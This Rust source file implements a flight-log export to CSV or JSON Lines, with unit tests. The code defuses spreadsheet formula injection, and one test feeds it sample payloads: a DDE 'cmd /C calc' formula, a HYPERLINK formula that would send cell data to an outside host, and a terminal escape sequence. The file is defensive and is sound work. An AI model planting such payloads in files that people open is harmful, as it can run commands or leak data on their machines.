//! `binlog export`: streams the records of selected message types as CSV
//! or JSON Lines.
//!
//! The writer never builds a row in memory: every value goes straight from
//! the payload bytes to the (buffered) output.

use std::borrow::Cow;
use std::fmt;
use std::io::{self, Write};

use binlog_core::{FieldDef, FieldType, FormatDef, ParseStats, Reader, Record, Value};

use crate::common::sanitize_text;

/// Output format of an export.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ExportFormat {
    /// Comma separated values with a header row. One message type only.
    Csv,
    /// One JSON object per line. Any number of message types.
    Jsonl,
}

impl ExportFormat {
    /// Parses `csv` or `jsonl`.
    pub fn from_name(name: &str) -> Option<Self> {
        match name {
            "csv" => Some(Self::Csv),
            "jsonl" => Some(Self::Jsonl),
            _ => None,
        }
    }
}

/// Options of an export.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
#[non_exhaustive]
pub struct ExportOptions {
    /// Write CSV text cells exactly as logged: no formula guard and no
    /// escaping of control characters (see [`export`]). Off by default and
    /// not offered on the command line; JSON Lines already carries every
    /// string exactly, in JSON escapes. No effect on JSON Lines.
    pub raw_text: bool,
}

/// Why an export could not run.
#[derive(Debug)]
pub enum ExportError {
    /// CSV has one header row, so it takes exactly one message type.
    CsvNeedsOneType(usize),
    /// No message type was given.
    NoTypes,
    /// Writing the output failed.
    Io(io::Error),
}

impl fmt::Display for ExportError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::CsvNeedsOneType(n) => write!(
                f,
                "CSV export takes exactly one message type ({n} given): the columns differ \
                 between types. Use --format jsonl for several types, or run one export per type"
            ),
            Self::NoTypes => f.write_str("no message type given"),
            Self::Io(err) => write!(f, "write failed: {err}"),
        }
    }
}

impl std::error::Error for ExportError {}

impl From<io::Error> for ExportError {
    fn from(err: io::Error) -> Self {
        Self::Io(err)
    }
}

/// What an export wrote.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ExportOutcome {
    /// Rows written per requested type, in the order of the request.
    pub rows: Vec<(String, u64)>,
    /// CSV only: records that were left out because their message type had
    /// been redefined with columns other than those of the header row.
    pub layout_mismatch_rows: u64,
    /// Parse statistics of the whole log.
    pub stats: ParseStats,
}

impl ExportOutcome {
    /// Total rows written.
    pub fn total_rows(&self) -> u64 {
        self.rows.iter().map(|(_, n)| n).sum()
    }
}

/// Exports the records of `types` from a log image to `out`.
///
/// CSV: a header row with the column names, then one row per record.
/// Strings are quoted when they contain a comma, a quote or a line break;
/// `a` arrays are written as 32 space separated integers; non-finite floats
/// as `NaN`, `inf` or `-inf`. If the log defines the message type but holds
/// no records of it, only the header is written.
///
/// CSV text cells (string columns and the header names, never numbers)
/// are made safe to open in a spreadsheet, since a log can carry any
/// text: control characters other than tab become visible escapes such as
/// `\x1b` (see [`sanitize_text`]), and a cell that starts with `=`, `+`,
/// `-`, `@`, tab or carriage return, which Excel and LibreOffice would
/// evaluate as a formula, gets a leading `'` and is quoted. Few real
/// strings start that way; `FILE.FileName` paths such as `@SYS/uarts.txt`
/// do, and are written as `"'@SYS/uarts.txt"`. JSON Lines keeps every
/// string exact. [`ExportOptions::raw_text`] turns this off.
///
/// A CSV file has one header row. If the log redefines the message type
/// with a different format or column list (two logs joined into one file,
/// or a damaged `FMT` record), the records of the other layout would not
/// line up with the header, so they are left out and counted in
/// [`ExportOutcome::layout_mismatch_rows`]. JSON Lines names every column
/// in every row and keeps them all.
///
/// JSON Lines: one object per record with a `"type"` key followed by the
/// columns. Arrays are JSON arrays and non-finite floats are `null`. Keys
/// are unique: a column that repeats a name, or is itself named `type`,
/// gets a number, as in `type_2`.
/// Records appear in log order, so several types interleave by time.
///
/// Binary data: `FILE.Data` holds a 64 byte chunk of a logged file and may
/// contain NUL bytes. Both formats write it as 128 lowercase hex digits;
/// the first `Length` bytes of the chunk are valid.
pub fn export<W: Write>(
    data: &[u8],
    types: &[String],
    format: ExportFormat,
    out: &mut W,
) -> Result<ExportOutcome, ExportError> {
    export_with_options(data, types, format, ExportOptions::default(), out)
}

/// [`export`] with options.
pub fn export_with_options<W: Write>(
    data: &[u8],
    types: &[String],
    format: ExportFormat,
    options: ExportOptions,
    out: &mut W,
) -> Result<ExportOutcome, ExportError> {
    let raw = options.raw_text;
    if types.is_empty() {
        return Err(ExportError::NoTypes);
    }
    if format == ExportFormat::Csv && types.len() != 1 {
        return Err(ExportError::CsvNeedsOneType(types.len()));
    }
    let mut rows = vec![0u64; types.len()];
    // Per layout serial: 0 = not looked at yet, 1 = skip, n + 2 = wanted
    // type n, MISMATCH = wanted, but not the layout of the CSV header.
    const MISMATCH: u32 = u32::MAX;
    let mut wanted: Vec<u32> = Vec::new();
    // Format string and column list the CSV header was written for.
    let mut header: Option<(String, String)> = None;
    // JSON Lines: the keys of each wanted layout, by layout serial.
    let mut keys: Vec<Vec<String>> = Vec::new();
    let mut layout_mismatch_rows = 0u64;
    let mut reader = Reader::new(data);
    while let Some(record) = reader.next_record() {
        let slot = record.format().serial() as usize;
        if slot >= wanted.len() {
            wanted.resize(slot + 1, 0);
            keys.resize(slot + 1, Vec::new());
        }
        if wanted[slot] == 0 {
            let def = record.format();
            let position = types.iter().position(|t| t == def.name());
            wanted[slot] = match (position, &header) {
                (None, _) => 1,
                (Some(_), Some((format, columns)))
                    if format != def.format() || columns != def.columns() =>
                {
                    MISMATCH
                }
                (Some(index), _) => index as u32 + 2,
            };
            if position.is_some() && format == ExportFormat::Jsonl {
                keys[slot] = json_keys(def);
            }
        }
        if wanted[slot] < 2 {
            continue;
        }
        if wanted[slot] == MISMATCH {
            layout_mismatch_rows += 1;
            continue;
        }
        let index = (wanted[slot] - 2) as usize;
        match format {
            ExportFormat::Csv => {
                if header.is_none() {
                    let def = record.format();
                    write_csv_header(out, def, raw)?;
                    header = Some((def.format().to_owned(), def.columns().to_owned()));
                }
                write_csv_row(out, &record, raw)?;
            }
            ExportFormat::Jsonl => write_json_row(out, &record, &keys[slot])?,
        }
        rows[index] += 1;
    }
    if format == ExportFormat::Csv && header.is_none() {
        if let Some(def) = reader.format_by_name(&types[0]) {
            write_csv_header(out, def, raw)?;
        }
    }
    out.flush()?;
    Ok(ExportOutcome {
        rows: types.iter().cloned().zip(rows).collect(),
        layout_mismatch_rows,
        stats: reader.stats(),
    })
}

fn column_name(def: &FormatDef, index: usize) -> String {
    match def.fields().get(index).map(|f| f.name()) {
        Some(name) if !name.is_empty() => name.to_owned(),
        _ => format!("field{index}"),
    }
}

/// The JSON keys of the columns of a layout. A parser keeps one value per
/// key, so a name that is already taken gets a number.
fn json_keys(def: &FormatDef) -> Vec<String> {
    let names: Vec<String> = (0..def.fields().len())
        .map(|index| column_name(def, index))
        .collect();
    let mut keys = vec![String::from("type")];
    for name in &names {
        let mut key = name.clone();
        let mut number = 2;
        while keys.contains(&key) || (key != *name && names.contains(&key)) {
            key = format!("{name}_{number}");
            number += 1;
        }
        keys.push(key);
    }
    keys.remove(0);
    keys
}

fn write_csv_header<W: Write>(out: &mut W, def: &FormatDef, raw: bool) -> io::Result<()> {
    for index in 0..def.fields().len() {
        if index > 0 {
            out.write_all(b",")?;
        }
        write_csv_text(out, &column_name(def, index), raw)?;
    }
    out.write_all(b"\n")
}

/// True for the one column that carries binary data in a string field:
/// `FILE.Data` (format character `Z`). pymavlink special-cases it too.
fn is_binary_column(binary_message: bool, field: &FieldDef) -> bool {
    binary_message && field.ty() == FieldType::Str64
}

fn is_binary_message(record: &Record<'_, '_>) -> bool {
    record.name() == "FILE"
}

fn write_hex<W: Write>(out: &mut W, bytes: &[u8]) -> io::Result<()> {
    const DIGITS: &[u8; 16] = b"0123456789abcdef";
    let mut buf = [0u8; 128];
    for chunk in bytes.chunks(64) {
        for (i, byte) in chunk.iter().enumerate() {
            buf[2 * i] = DIGITS[usize::from(byte >> 4)];
            buf[2 * i + 1] = DIGITS[usize::from(byte & 0x0f)];
        }
        out.write_all(&buf[..chunk.len() * 2])?;
    }
    Ok(())
}

fn write_csv_row<W: Write>(out: &mut W, record: &Record<'_, '_>, raw: bool) -> io::Result<()> {
    let binary = is_binary_message(record);
    for (index, (field, value)) in record.values().enumerate() {
        if index > 0 {
            out.write_all(b",")?;
        }
        if is_binary_column(binary, field) {
            if let Some(raw) = record.raw_field(index) {
                write_hex(out, raw)?;
            }
            continue;
        }
        match value {
            None => {}
            Some(Value::Int(v)) => write_i64(out, v)?,
            Some(Value::UInt(v)) => write_u64(out, v)?,
            Some(Value::F32(v)) => write!(out, "{v}")?,
            Some(Value::F64(v)) => write!(out, "{v}")?,
            // An empty line is not a row to most CSV readers.
            Some(Value::Str("")) if record.len() == 1 => out.write_all(b"\"\"")?,
            Some(Value::Str(s)) => write_csv_text(out, s, raw)?,
            Some(Value::Bytes(b)) => write_csv_text(out, &latin1(b), raw)?,
            Some(Value::I16Array(array)) => {
                for (i, item) in array.iter().enumerate() {
                    if i > 0 {
                        out.write_all(b" ")?;
                    }
                    write_i64(out, i64::from(item))?;
                }
            }
        }
    }
    out.write_all(b"\n")
}

/// First characters that make a spreadsheet evaluate a cell as a formula
/// (the OWASP CSV injection list).
const FORMULA_PREFIXES: &[u8] = b"=+-@\t\r";

/// Writes one CSV text cell. Unless `raw`, control characters become
/// visible escapes and a formula prefix is defused with a leading `'`.
fn write_csv_text<W: Write>(out: &mut W, text: &str, raw: bool) -> io::Result<()> {
    let text: Cow<'_, str> = if raw {
        Cow::Borrowed(text)
    } else {
        sanitize_text(text)
    };
    let text = text.as_bytes();
    let formula = !raw && text.first().is_some_and(|b| FORMULA_PREFIXES.contains(b));
    let plain = !formula
        && !text
            .iter()
            .any(|b| matches!(b, b',' | b'"' | b'\n' | b'\r'));
    if plain {
        return out.write_all(text);
    }
    out.write_all(b"\"")?;
    if formula {
        out.write_all(b"'")?;
    }
    for chunk in text.split_inclusive(|b| *b == b'"') {
        out.write_all(chunk)?;
        if chunk.last() == Some(&b'"') {
            out.write_all(b"\"")?;
        }
    }
    out.write_all(b"\"")
}

fn write_json_row<W: Write>(
    out: &mut W,
    record: &Record<'_, '_>,
    keys: &[String],
) -> io::Result<()> {
    out.write_all(b"{\"type\":")?;
    write_json_string(out, record.name())?;
    let binary = is_binary_message(record);
    for (index, ((field, value), key)) in record.values().zip(keys).enumerate() {
        out.write_all(b",")?;
        write_json_string(out, key)?;
        out.write_all(b":")?;
        if is_binary_column(binary, field) {
            match record.raw_field(index) {
                Some(raw) => {
                    out.write_all(b"\"")?;
                    write_hex(out, raw)?;
                    out.write_all(b"\"")?;
                }
                None => out.write_all(b"null")?,
            }
            continue;
        }
        match value {
            None => out.write_all(b"null")?,
            Some(Value::Int(v)) => write_i64(out, v)?,
            Some(Value::UInt(v)) => write_u64(out, v)?,
            Some(Value::F32(v)) if v.is_finite() => write!(out, "{v}")?,
            Some(Value::F64(v)) if v.is_finite() => write!(out, "{v}")?,
            Some(Value::F32(_) | Value::F64(_)) => out.write_all(b"null")?,
            Some(Value::Str(s)) => write_json_string(out, s)?,
            Some(Value::Bytes(b)) => write_json_string(out, &latin1(b))?,
            Some(Value::I16Array(array)) => {
                out.write_all(b"[")?;
                for (i, item) in array.iter().enumerate() {
                    if i > 0 {
                        out.write_all(b",")?;
                    }
                    write_i64(out, i64::from(item))?;
                }
                out.write_all(b"]")?;
            }
        }
    }
    out.write_all(b"}\n")
}

fn write_json_string<W: Write>(out: &mut W, text: &str) -> io::Result<()> {
    out.write_all(b"\"")?;
    let bytes = text.as_bytes();
    let mut start = 0;
    for (i, &b) in bytes.iter().enumerate() {
        let escape: Option<&[u8]> = match b {
            b'"' => Some(b"\\\""),
            b'\\' => Some(b"\\\\"),
            b'\n' => Some(b"\\n"),
            b'\r' => Some(b"\\r"),
            b'\t' => Some(b"\\t"),
            0x00..=0x1f | 0x7f => None,
            _ => continue,
        };
        out.write_all(&bytes[start..i])?;
        match escape {
            Some(sequence) => out.write_all(sequence)?,
            None => write!(out, "\\u{b:04x}")?,
        }
        start = i + 1;
    }
    out.write_all(&bytes[start..])?;
    out.write_all(b"\"")
}

/// Decodes bytes that are not UTF-8 as ISO 8859-1, as pymavlink does.
fn latin1(bytes: &[u8]) -> String {
    bytes.iter().map(|&b| char::from(b)).collect()
}

fn write_u64<W: Write>(out: &mut W, mut value: u64) -> io::Result<()> {
    let mut buf = [0u8; 20];
    let mut at = buf.len();
    loop {
        at -= 1;
        buf[at] = b'0' + (value % 10) as u8;
        value /= 10;
        if value == 0 {
            break;
        }
    }
    out.write_all(&buf[at..])
}

fn write_i64<W: Write>(out: &mut W, value: i64) -> io::Result<()> {
    if value < 0 {
        out.write_all(b"-")?;
    }
    write_u64(out, value.unsigned_abs())
}

#[cfg(test)]
mod tests {
    use super::*;
    use binlog_core::synth::{LogBuilder, Val};

    fn sample() -> Vec<u8> {
        let mut log = LogBuilder::new();
        log.add_format(10, "BAT", "QBfcL", "TimeUS,Inst,Volt,Temp,Lat")
            .unwrap();
        log.add_format(11, "MSG", "QZ", "TimeUS,Message").unwrap();
        log.add_format(12, "ARR", "Bah", "Id,Data,").unwrap();
        log.add_format(13, "NONE", "B", "X").unwrap();
        log.add_record(
            10,
            &[
                Val::UInt(1000),
                Val::UInt(0),
                Val::Float(12.5),
                Val::Float(-3.25),
                Val::Float(-35.363_261),
            ],
        )
        .unwrap();
        log.add_record(11, &[Val::UInt(1500), Val::Str("plain text")])
            .unwrap();
        log.add_record(
            10,
            &[
                Val::UInt(2000),
                Val::UInt(1),
                Val::Float(f64::NAN),
                Val::Float(0.0),
                Val::Float(149.165_23),
            ],
        )
        .unwrap();
        log.add_record(
            11,
            &[Val::UInt(2500), Val::Str("with, comma and \"quotes\"\ttab")],
        )
        .unwrap();
        log.add_record(11, &[Val::UInt(2600), Val::Bytes(b"caf\xe9\x01")])
            .unwrap();
        log.add_record(12, &[Val::UInt(7), Val::Array(&[1, -2, 300]), Val::Int(-5)])
            .unwrap();
        log.add_record(
            10,
            &[
                Val::UInt(3000),
                Val::UInt(0),
                Val::Float(f64::INFINITY),
                Val::Float(327.67),
                Val::Float(0.0),
            ],
        )
        .unwrap();
        log.finish()
    }

    fn run(types: &[&str], format: ExportFormat) -> (String, ExportOutcome) {
        let types: Vec<String> = types.iter().map(|t| (*t).to_owned()).collect();
        let mut out = Vec::new();
        let outcome = export(&sample(), &types, format, &mut out).unwrap();
        (String::from_utf8(out).unwrap(), outcome)
    }

    #[test]
    fn csv_single_type() {
        let (text, outcome) = run(&["BAT"], ExportFormat::Csv);
        assert_eq!(
            text,
            "TimeUS,Inst,Volt,Temp,Lat\n\
             1000,0,12.5,-3.25,-35.363261\n\
             2000,1,NaN,0,149.16523\n\
             3000,0,inf,327.67,0\n"
        );
        assert_eq!(outcome.rows, [("BAT".to_owned(), 3)]);
        assert_eq!(outcome.total_rows(), 3);
        assert!(outcome.stats.is_clean());
    }

    #[test]
    fn csv_quotes_text_and_flattens_arrays() {
        let (text, _) = run(&["MSG"], ExportFormat::Csv);
        assert_eq!(
            text,
            "TimeUS,Message\n\
             1500,plain text\n\
             2500,\"with, comma and \"\"quotes\"\"\ttab\"\n\
             2600,caf\u{e9}\\x01\n"
        );
        let (text, _) = run(&["ARR"], ExportFormat::Csv);
        let zeros = " 0".repeat(29);
        assert_eq!(text, format!("Id,Data,field2\n7,1 -2 300{zeros},-5\n"));
    }

    #[test]
    fn csv_header_only_and_unknown_types() {
        let (text, outcome) = run(&["NONE"], ExportFormat::Csv);
        assert_eq!(text, "X\n");
        assert_eq!(outcome.total_rows(), 0);
        let (text, outcome) = run(&["NOPE"], ExportFormat::Csv);
        assert_eq!(text, "");
        assert_eq!(outcome.rows, [("NOPE".to_owned(), 0)]);
    }

    #[test]
    fn csv_leaves_out_records_of_a_redefined_layout() {
        // Two logs joined into one file; the second firmware added a
        // column. Its rows used to be written under the first header.
        let mut log = LogBuilder::new();
        log.add_format(10, "BAT", "QBf", "TimeUS,Inst,Volt")
            .unwrap();
        log.add_record(10, &[Val::UInt(1), Val::UInt(0), Val::Float(12.5)])
            .unwrap();
        log.add_format(10, "BAT", "QBff", "TimeUS,Inst,Curr,Volt")
            .unwrap();
        for t in [2, 3] {
            let row = [
                Val::UInt(t),
                Val::UInt(0),
                Val::Float(9.0),
                Val::Float(12.0),
            ];
            log.add_record(10, &row).unwrap();
        }
        // The first layout again, under another type id: same table.
        log.add_format(11, "BAT", "QBf", "TimeUS,Inst,Volt")
            .unwrap();
        log.add_record(11, &[Val::UInt(4), Val::UInt(0), Val::Float(11.5)])
            .unwrap();
        let bytes = log.finish();

        let mut out = Vec::new();
        let types = [String::from("BAT")];
        let outcome = export(&bytes, &types, ExportFormat::Csv, &mut out).unwrap();
        assert_eq!(
            String::from_utf8(out).unwrap(),
            "TimeUS,Inst,Volt\n1,0,12.5\n4,0,11.5\n"
        );
        assert_eq!(outcome.rows, [(String::from("BAT"), 2)]);
        assert_eq!(outcome.layout_mismatch_rows, 2);

        // JSON Lines names its columns per row and keeps everything.
        let mut out = Vec::new();
        let outcome = export(&bytes, &types, ExportFormat::Jsonl, &mut out).unwrap();
        assert_eq!(outcome.total_rows(), 4);
        assert_eq!(outcome.layout_mismatch_rows, 0);
        assert!(String::from_utf8(out).unwrap().contains("\"Curr\":9"));
    }

    #[test]
    fn csv_refuses_several_types() {
        let types = vec!["BAT".to_owned(), "MSG".to_owned()];
        let mut out = Vec::new();
        let err = export(&sample(), &types, ExportFormat::Csv, &mut out).unwrap_err();
        assert!(matches!(err, ExportError::CsvNeedsOneType(2)));
        assert!(err.to_string().contains("exactly one message type"));
        assert!(out.is_empty());
        let err = export(&sample(), &[], ExportFormat::Jsonl, &mut out).unwrap_err();
        assert!(matches!(err, ExportError::NoTypes));
    }

    #[test]
    fn jsonl_single_and_multiple_types() {
        let (text, outcome) = run(&["BAT"], ExportFormat::Jsonl);
        assert_eq!(
            text,
            "{\"type\":\"BAT\",\"TimeUS\":1000,\"Inst\":0,\"Volt\":12.5,\"Temp\":-3.25,\"Lat\":-35.363261}\n\
             {\"type\":\"BAT\",\"TimeUS\":2000,\"Inst\":1,\"Volt\":null,\"Temp\":0,\"Lat\":149.16523}\n\
             {\"type\":\"BAT\",\"TimeUS\":3000,\"Inst\":0,\"Volt\":null,\"Temp\":327.67,\"Lat\":0}\n"
        );
        assert_eq!(outcome.total_rows(), 3);

        let (text, outcome) = run(&["MSG", "BAT", "ARR"], ExportFormat::Jsonl);
        assert_eq!(
            outcome.rows,
            [
                ("MSG".to_owned(), 3),
                ("BAT".to_owned(), 3),
                ("ARR".to_owned(), 1)
            ]
        );
        let lines: Vec<&str> = text.lines().collect();
        assert_eq!(lines.len(), 7);
        // Log order is kept, so the types interleave.
        let kinds: Vec<String> = lines
            .iter()
            .map(|line| {
                let value: serde_json::Value = serde_json::from_str(line).unwrap();
                value["type"].as_str().unwrap().to_owned()
            })
            .collect();
        assert_eq!(kinds, ["BAT", "MSG", "BAT", "MSG", "MSG", "ARR", "BAT"]);
        let quoted: serde_json::Value = serde_json::from_str(lines[3]).unwrap();
        assert_eq!(quoted["Message"], "with, comma and \"quotes\"\ttab");
        let latin: serde_json::Value = serde_json::from_str(lines[4]).unwrap();
        assert_eq!(latin["Message"], "caf\u{e9}\u{1}");
        let array: serde_json::Value = serde_json::from_str(lines[5]).unwrap();
        assert_eq!(array["Data"].as_array().unwrap().len(), 32);
        assert_eq!(array["Data"][1], -2);
        assert_eq!(array["field2"], -5);
    }

    /// A script can log a column named `type` or use a name twice. The
    /// row then had the same key twice, and a JSON parser dropped a value.
    #[test]
    fn jsonl_keys_are_unique() {
        let mut log = LogBuilder::new();
        log.add_format(10, "SCR", "BBBBB", "type,A,A,A_2,").unwrap();
        let row: Vec<Val<'_>> = (1..=5).map(Val::UInt).collect();
        log.add_record(10, &row).unwrap();
        let bytes = log.finish();
        let mut out = Vec::new();
        export(&bytes, &["SCR".to_owned()], ExportFormat::Jsonl, &mut out).unwrap();
        assert_eq!(
            String::from_utf8(out).unwrap(),
            "{\"type\":\"SCR\",\"type_2\":1,\"A\":2,\"A_3\":3,\"A_2\":4,\"field4\":5}\n"
        );
    }

    /// Old logs have a `MSG` with one column. An empty text was written as
    /// an empty line, which CSV readers skip.
    #[test]
    fn csv_row_of_one_empty_cell_is_not_a_blank_line() {
        let mut log = LogBuilder::new();
        log.add_format(10, "MSG", "Z", "Message").unwrap();
        for text in ["a", "", "b"] {
            log.add_record(10, &[Val::Str(text)]).unwrap();
        }
        let bytes = log.finish();
        let mut out = Vec::new();
        export(&bytes, &["MSG".to_owned()], ExportFormat::Csv, &mut out).unwrap();
        assert_eq!(String::from_utf8(out).unwrap(), "Message\na\n\"\"\nb\n");
    }

    #[test]
    fn file_data_is_exported_as_hex() {
        let mut log = LogBuilder::new();
        log.add_format(20, "FILE", "NIBZ", "FileName,Offset,Length,Data")
            .unwrap();
        // A Z column of any other message stays a string.
        log.add_format(21, "MSG", "QZ", "TimeUS,Message").unwrap();
        log.add_record(
            20,
            &[
                Val::Str("@SYS/x.bin"),
                Val::UInt(64),
                Val::UInt(6),
                Val::Bytes(b"a\0\xff,\n\""),
            ],
        )
        .unwrap();
        log.add_record(21, &[Val::UInt(1), Val::Bytes(b"a\0b")])
            .unwrap();
        let bytes = log.finish();
        let hex = format!("6100ff2c0a22{}", "00".repeat(58));
        assert_eq!(hex.len(), 128);

        let mut out = Vec::new();
        export(&bytes, &["FILE".to_owned()], ExportFormat::Csv, &mut out).unwrap();
        assert_eq!(
            String::from_utf8(out).unwrap(),
            format!("FileName,Offset,Length,Data\n\"'@SYS/x.bin\",64,6,{hex}\n")
        );

        let types = ["FILE".to_owned(), "MSG".to_owned()];
        let mut out = Vec::new();
        export(&bytes, &types, ExportFormat::Jsonl, &mut out).unwrap();
        let text = String::from_utf8(out).unwrap();
        let rows: Vec<serde_json::Value> = text
            .lines()
            .map(|line| serde_json::from_str(line).unwrap())
            .collect();
        assert_eq!(rows[0]["FileName"], "@SYS/x.bin");
        assert_eq!(rows[0]["Length"], 6);
        assert_eq!(rows[0]["Data"], hex.as_str());
        assert_eq!(rows[1]["Message"], "a");
    }

    /// BL-5: text cells that a spreadsheet would run as a formula, raw
    /// control bytes, and a column name that is a formula.
    #[test]
    fn csv_text_cells_are_safe_for_spreadsheets() {
        let mut log = LogBuilder::new();
        log.add_format(11, "MSG", "QZ", "TimeUS,=Message").unwrap();
        log.add_format(12, "NUM", "Qfi", "TimeUS,Val,Int").unwrap();
        let texts: [&[u8]; 9] = [
            b"=HYPERLINK(\"http://example.invalid/?\"&A1)",
            b"=cmd|' /C calc'!A0",
            b"@SUM(1+1)*cmd|' /C calc'!A0",
            b"+1+1",
            b"-2+3",
            b"\tTAB",
            b"\r=CR",
            b"A\x1b[2Jesc",
            b"plain text",
        ];
        for (i, text) in texts.iter().enumerate() {
            log.add_record(11, &[Val::UInt(i as u64), Val::Bytes(text)])
                .unwrap();
        }
        log.add_record(12, &[Val::UInt(9), Val::Float(-3.25), Val::Int(-7)])
            .unwrap();
        let bytes = log.finish();
        let csv = |types: &str, raw: bool| {
            let mut out = Vec::new();
            let options = ExportOptions { raw_text: raw };
            export_with_options(
                &bytes,
                &[types.to_owned()],
                ExportFormat::Csv,
                options,
                &mut out,
            )
            .unwrap();
            String::from_utf8(out).unwrap()
        };
        assert_eq!(
            csv("MSG", false),
            "TimeUS,\"'=Message\"\n\
             0,\"'=HYPERLINK(\"\"http://example.invalid/?\"\"&A1)\"\n\
             1,\"'=cmd|' /C calc'!A0\"\n\
             2,\"'@SUM(1+1)*cmd|' /C calc'!A0\"\n\
             3,\"'+1+1\"\n\
             4,\"'-2+3\"\n\
             5,\"'\tTAB\"\n\
             6,\\x0d=CR\n\
             7,A\\x1b[2Jesc\n\
             8,plain text\n"
        );
        // Numbers are never touched: a minus sign is data there.
        assert_eq!(csv("NUM", false), "TimeUS,Val,Int\n9,-3.25,-7\n");
        // The default export is the safe one.
        let mut out = Vec::new();
        export(&bytes, &["MSG".to_owned()], ExportFormat::Csv, &mut out).unwrap();
        assert_eq!(String::from_utf8(out).unwrap(), csv("MSG", false));
        // raw_text writes the bytes as logged, as before the fix.
        let raw = csv("MSG", true);
        assert!(raw.starts_with("TimeUS,=Message\n0,\"=HYPERLINK("));
        assert!(raw.contains("\n1,=cmd|' /C calc'!A0\n"));
        assert!(raw.contains("\n7,A\x1b[2Jesc\n"));
        // JSON Lines keeps every string exact.
        let mut out = Vec::new();
        export(&bytes, &["MSG".to_owned()], ExportFormat::Jsonl, &mut out).unwrap();
        let rows: Vec<serde_json::Value> = String::from_utf8(out)
            .unwrap()
            .lines()
            .map(|line| serde_json::from_str(line).unwrap())
            .collect();
        assert_eq!(rows[1]["=Message"], "=cmd|' /C calc'!A0");
        assert_eq!(rows[7]["=Message"], "A\x1b[2Jesc");
    }

    #[test]
    fn integers_print_exactly() {
        let mut out = Vec::new();
        for v in [0u64, 9, 10, 12_345, u64::MAX] {
            write_u64(&mut out, v).unwrap();
            out.push(b' ');
        }
        for v in [0i64, -1, i64::MIN, i64::MAX] {
            write_i64(&mut out, v).unwrap();
            out.push(b' ');
        }
        assert_eq!(
            String::from_utf8(out).unwrap(),
            "0 9 10 12345 18446744073709551615 0 -1 -9223372036854775808 9223372036854775807 "
        );
    }

    #[test]
    fn format_names() {
        assert_eq!(ExportFormat::from_name("csv"), Some(ExportFormat::Csv));
        assert_eq!(ExportFormat::from_name("jsonl"), Some(ExportFormat::Jsonl));
        assert_eq!(ExportFormat::from_name("json"), None);
    }

    #[test]
    fn write_errors_surface() {
        struct Full;
        impl Write for Full {
            fn write(&mut self, _: &[u8]) -> io::Result<usize> {
                Err(io::Error::new(io::ErrorKind::BrokenPipe, "closed"))
            }
            fn flush(&mut self) -> io::Result<()> {
                Ok(())
            }
        }
        let err = export(&sample(), &["BAT".to_owned()], ExportFormat::Csv, &mut Full).unwrap_err();
        match err {
            ExportError::Io(io_err) => assert_eq!(io_err.kind(), io::ErrorKind::BrokenPipe),
            other => panic!("unexpected error: {other}"),
        }
    }
}
